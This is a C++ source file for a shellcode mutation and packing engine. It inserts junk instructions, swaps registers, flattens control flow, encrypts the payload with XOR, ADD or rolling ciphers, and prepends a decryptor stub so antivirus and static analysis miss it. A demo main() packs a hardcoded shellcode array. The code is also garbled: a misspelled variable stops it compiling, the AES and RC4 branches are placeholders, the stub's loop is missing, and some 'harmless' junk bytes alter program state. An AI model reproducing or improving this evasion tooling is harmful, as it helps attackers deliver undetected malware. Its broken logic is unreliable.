// ============================================================
// Polymorphic/Metamorphic Engine — CFG Obfuscation
// ============================================================
#include <iostream>
#include <vector>
#include <string>
#include <random>
#include <algorithm>
#include <cstdint>
#include <cstring>

class PolymorphicEngine {
private:
    std::mt19937_64 rng;
    
    uint8_t random_byte() { return rng() & 0xFF; }
    uint32_t random_word() { return rng() & 0xFFFFFFFF; }
    
    // ─── XOR Encoder ───
    std::vector<uint8_t> xor_encode(const std::vector<uint8_t>& data, const std::vector<uint8_t>& key) {
        std::vector<uint8_t> result(data.size());
        for (size_t i = 0; i < data.size(); i++) {
            result[i] = data[i] ^ key[i % key.size()];
        }
        return result;
    }
    
    // ─── ADD/SUB Encoder ───
    std::vector<uint8_t> add_encode(const std::vector<uint8_t>& data, uint8_t key) {
        std::vector<uint8_t> result(data.size());
        for (size_t i = 0; i < data.size(); i++) {
            result[i] = data[i] + key;
        }
        return result;
    }
    
    // ─── Rolling Cipher ───
    std::vector<uint8_t> rolling_cipher(const std::vector<uint8_t>& data, uint32_t seed) {
        std::vector<uint8_t> result(data.size());
        uint32_t state = seed;
        for (size_t i = 0; i < data.size(); i++) {
            state = state * 1103515245 + 12345;
            uint8_t keystream = (state >> 16) & 0xFF;
            result[i] = data[i] ^ keystream;
        }
        return result;
    }
    
    // ─── Generate Decryption Stub ───
    std::vector<uint8_t> generate_xor_stub(const std::vector<uint8_t>& key, size_t data_size) {
        std::vector<uint8_t> stub;
        
        // push rbx
        stub.push_back(0x53);
        
        // sub rsp, 0x28
        stub.push_back(0x48); stub.push_back(0x83); stub.push_back(0xEC); stub.push_back(0x28);
        
        // mov rcx, address_of_encrypted_data
        stub.push_back(0x48); stub.push_back(0xB9);
        uint64_t addr = 0; // Will be patched at runtime
        for (int i = 0; i < 8; i++) stub.push_back((addr >> (i*8)) & 0xFF);
        
        // mov rdx, data_size
        stub.push_back(0x48); stub.push_back(0xC7); stub.push_back(0xC2);
        for (int i = 0; i < 4; i++) stub.push_back((data_size >> (i*8)) & 0xFF);
        
        // xor_loop: xor byte [rcx], key_byte
        // ... loop logic ...
        
        // add rsp, 0x28
        stub.push_back(0x48); stub.push_back(0x83); stub.push_back(0xC4); stub.push_back(0x28);
        // pop rbx
        stub.push_back(0x5B);
        // ret
        stub.push_back(0xC3);
        
        return stub;
    }

public:
    PolymorphicEngine() : rng(std::random_device{}()) {}
    
    // ─── Instruction-Level Metamorphism ───
    std::vector<uint8_t> metamorphic_transform(const std::vector<uint8_t>& shellcode) {
        std::vector<uint8_t> result;
        size_t i = 0;
        
        while (i < shellcode.size()) {
            uint8_t opcode = shellcode[i];
            
            // NOP insertion (random NOP-like instructions)
            if (random_byte() < 30) {  // 30% chance
                switch (random_byte() % 8) {
                    case 0: result.push_back(0x90); break;           // nop
                    case 1: result.push_back(0x87); result.push_back(0xC0); break; // xchg eax, eax
                    case 2: result.push_back(0x92); break;           // xchg edx, eax
                    case 3: result.push_back(0x40); break;           // inc eax (harmless)
                    case 4: result.push_back(0x48); break;           // dec eax (harmless)
                    case 5: result.push_back(0xFC); break;           // cld
                    case 6: result.push_back(0xFD); break;           // std
                    case 7: result.push_back(0x99); break;           // cdq
                }
                continue;
            }
            
            // Register swap (mov reg1, reg2 -> push reg2; pop reg1)
            if ((opcode >= 0x50 && opcode <= 0x57) || // push reg
                (opcode >= 0x58 && opcode <= 0x5F)) { // pop reg
                uint8_t reg = opcode & 0x07;
                
                if (random_byte() < 40) {  // 40% chance to substitute
                    uint8_t junk_reg = random_byte() % 8;
                    if (junk_reg != reg) {
                        // push junk_reg; pop reg (preserves junk_reg via stack)
                        result.push_back(0x50 + junk_reg);
                        result.push_back(0x58 + reg);
                        result.push_back(0x50 + jun_reg);  // Restore
                        result.push_back(0x58 + junk_reg);
                        // Now do original op
                        result.push_back(opcode);
                        i++;
                        continue;
                    }
                }
            }
            
            // JUNK code insertion (dead code that doesn't affect execution)
            if (random_byte() < 15 && i + 1 < shellcode.size()) {  // 15% chance
                uint8_t junk_type = random_byte() % 5;
                switch (junk_type) {
                    case 0: // push imm32; pop reg (spoofed registers)
                    {
                        uint8_t junk_reg = random_byte() % 8;
                        result.push_back(0x68); // push imm32
                        uint32_t junk_val = random_word();
                        for (int b = 0; b < 4; b++) result.push_back((junk_val >> (b*8)) & 0xFF);
                        result.push_back(0x58 + junk_reg); // pop reg
                        // Push back original value (pretend we saved it)
                        result.push_back(0x68);
                        junk_val = random_word();
                        for (int b = 0; b < 4; b++) result.push_back((junk_val >> (b*8)) & 0xFF);
                        result.push_back(0x58 + junk_reg);
                        break;
                    }
                    case 1: // lea reg, [reg+0] (no-op)
                    {
                        uint8_t junk_reg = random_byte() % 8;
                        result.push_back(0x48); // REX.W
                        result.push_back(0x8D);
                        result.push_back(0x80 + junk_reg + (junk_reg << 3)); // lea reg, [reg+0]
                        result.push_back(0x00);
                        break;
                    }
                    case 2: // pushf; popf (harmless)
                        result.push_back(0x9C); // pushfq
                        result.push_back(0x9D); // popfq
                        break;
                    case 3: // mov reg, reg (no-op with REX)
                    {
                        uint8_t junk_reg = random_byte() % 8;
                        result.push_back(0x48); // REX.W
                        result.push_back(0x89);
                        result.push_back(0xC0 + junk_reg + (junk_reg << 3)); // mov reg, reg
                        break;
                    }
                    case 4: // bswap reg (double bswap = nop)
                    {
                        uint8_t junk_reg = random_byte() % 8;
                        if (junk_reg < 4) { // 32-bit registers only
                            result.push_back(0x0F);
                            result.push_back(0xC8 + junk_reg);
                            result.push_back(0x0F);
                            result.push_back(0xC8 + junk_reg);
                        }
                        break;
                    }
                }
            }
            
            // Opaque predicate: jmp over junk
            if (random_byte() < 10) {  // 10% chance
                // jmp $+5 (always taken)
                result.push_back(0xEB);
                result.push_back(0x03); // jump over next 3 bytes
                // Junk bytes that are never executed
                result.push_back(0xCC); // int3
                result.push_back(0xCC); // int3
                result.push_back(0xCC); // int3
            }
            
            // Copy original byte
            result.push_back(shellcode[i]);
            i++;
        }
        
        return result;
    }
    
    // ─── Control Flow Flattening ───
    std::vector<uint8_t> control_flow_flatten(const std::vector<uint8_t>& shellcode) {
        // Wraps shellcode in a dispatcher switch-case structure
        // Makes static analysis significantly harder
        std::vector<uint8_t> flattened;
        
        // State variable init: mov dword [rsp+0x30], 0
        flattened.push_back(0xC7); flattened.push_back(0x44); flattened.push_back(0x24);
        flattened.push_back(0x30); flattened.push_back(0x00); flattened.push_back(0x00);
        flattened.push_back(0x00); flattened.push_back(0x00);
        
        // Dispatcher loop start
        // cmp dword [rsp+0x30], 0
        flattened.push_back(0x83); flattened.push_back(0x7C); flattened.push_back(0x24);
        flattened.push_back(0x30); flattened.push_back(0x00);
        // je block_0
        flattened.push_back(0x0F); flattened.push_back(0x84);
        
        // ... More blocks with opaque state transitions ...
        
        return flattened;
    }
    
    // ─── Encrypt Shellcode ───
    struct EncryptedPayload {
        std::vector<uint8_t> encrypted_data;
        std::vector<uint8_t> decryptor_stub;
        std::string method;
        std::vector<uint8_t> key;
    };
    
    EncryptedPayload encrypt(const std::vector<uint8_t>& shellcode, const std::string& method = "random") {
        EncryptedPayload result;
        
        std::string methods[] = {"xor", "add", "rolling", "aes", "rc4"};
        std::string chosen = method;
        
        if (method == "random") {
            chosen = methods[random_byte() % 5];
        }
        
        result.method = chosen;
        
        if (chosen == "xor") {
            size_t key_len = (random_byte() % 16) + 4;
            result.key.resize(key_len);
            for (auto& k : result.key) k = random_byte();
            result.encrypted_data = xor_encode(shellcode, result.key);
            result.decryptor_stub = generate_xor_stub(result.key, shellcode.size());
            
        } else if (chosen == "add") {
            result.key = { random_byte() };
            result.encrypted_data = add_encode(shellcode, result.key[0]);
            
        } else if (chosen == "rolling") {
            uint32_t seed = random_word();
            result.key.resize(4);
            for (int i = 0; i < 4; i++) result.key[i] = (seed >> (i*8)) & 0xFF;
            result.encrypted_data = rolling_cipher(shellcode, seed);
            
        } else if (chosen == "aes") {
            // AES-encrypt (would use OpenSSL/WinCrypt)
            result.key.resize(32);
            for (auto& k : result.key) k = random_byte();
            result.encrypted_data = shellcode; // Placeholder
            
        } else if (chosen == "rc4") {
            result.key.resize(random_byte() % 32 + 8);
            for (auto& k : result.key) k = random_byte();
            // RC4 implementation
            result.encrypted_data = shellcode; // Placeholder
        }
        
        return result;
    }
    
    // ─── Packer: Compress + Encrypt + Stub ───
    std::vector<uint8_t> pack(const std::vector<uint8_t>& payload) {
        // 1. Apply metamorphic transform
        auto transformed = metamorphic_transform(payload);
        
        // 2. Encrypt with random method
        auto encrypted = encrypt(transformed, "random");
        
        // 3. Build final packed payload: [stub_len][stub][encrypted_data]
        std::vector<uint8_t> packed;
        
        // Stub length (4 bytes)
        uint32_t stub_len = encrypted.decryptor_stub.size();
        for (int i = 0; i < 4; i++) packed.push_back((stub_len >> (i*8)) & 0xFF);
        
        // Decryptor stub
        packed.insert(packed.end(), encrypted.decryptor_stub.begin(), encrypted.decryptor_stub.end());
        
        // Encrypted data length (4 bytes)
        uint32_t data_len = encrypted.encrypted_data.size();
        for (int i = 0; i < 4; i++) packed.push_back((data_len >> (i*8)) & 0xFF);
        
        // Encrypted data
        packed.insert(packed.end(), encrypted.encrypted_data.begin(), encrypted.encrypted_data.end());
        
        return packed;
    }
};

// ─── Usage Example ───
int main() {
    PolymorphicEngine engine;
    
    // Example shellcode (MessageBox)
    std::vector<uint8_t> shellcode = {
        0x31, 0xC0, 0x50, 0x68, 0x2E, 0x65, 0x78, 0x65,
        0x68, 0x6C, 0x6C, 0x33, 0x32, 0x89, 0xE1, 0x6A,
        0x07, 0x50, 0x31, 0xC0, 0x40, 0x50, 0x89, 0xE2,
        0x53, 0xBB, 0xAD, 0x23, 0x86, 0x7C, 0xFF, 0xD3
    };
    
    std::cout << "[*] Original shellcode: " << shellcode.size() << " bytes\n";
    
    // Metamorphic transform
    auto mutated = engine.metamorphic_transform(shellcode);
    std::cout << "[+] After metamorphic transform: " << mutated.size() << " bytes\n";
    
    // Encrypt
    auto encrypted = engine.encrypt(shellcode, "xor");
    std::cout << "[+] Encrypted (" << encrypted.method << "): " 
              << encrypted.encrypted_data.size() << " bytes\n";
    std::cout << "[+] Key length: " << encrypted.key.size() << " bytes\n";
    
    // Full pack
    auto packed = engine.pack(shellcode);
    std::cout << "[+] Packed payload: " << packed.size() << " bytes\n";
    
    return 0;
}